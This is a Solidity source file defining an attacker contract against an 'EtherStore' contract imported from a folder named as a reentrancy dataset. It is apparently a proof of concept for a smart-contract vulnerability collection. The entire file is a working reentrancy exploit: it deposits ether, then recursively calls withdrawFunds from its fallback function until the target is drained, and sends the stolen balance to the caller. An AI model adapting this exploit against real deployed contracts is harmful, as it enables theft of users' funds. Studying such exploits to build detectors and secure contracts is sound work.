pragma solidity ^0.4.24;

import "../dataset/reentrancy/etherstore.sol";

contract EtherStoreAttacker {
    EtherStore public store;
    uint256 public amount = 1 ether;

    constructor(address _store) public {
        store = EtherStore(_store);
    }

    function attack() public payable {
        require(msg.value >= amount);
        store.depositFunds.value(amount)();
        store.withdrawFunds(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function () external payable {
        if (address(store).balance >= amount) {
            store.withdrawFunds(amount);
        }
    }
}
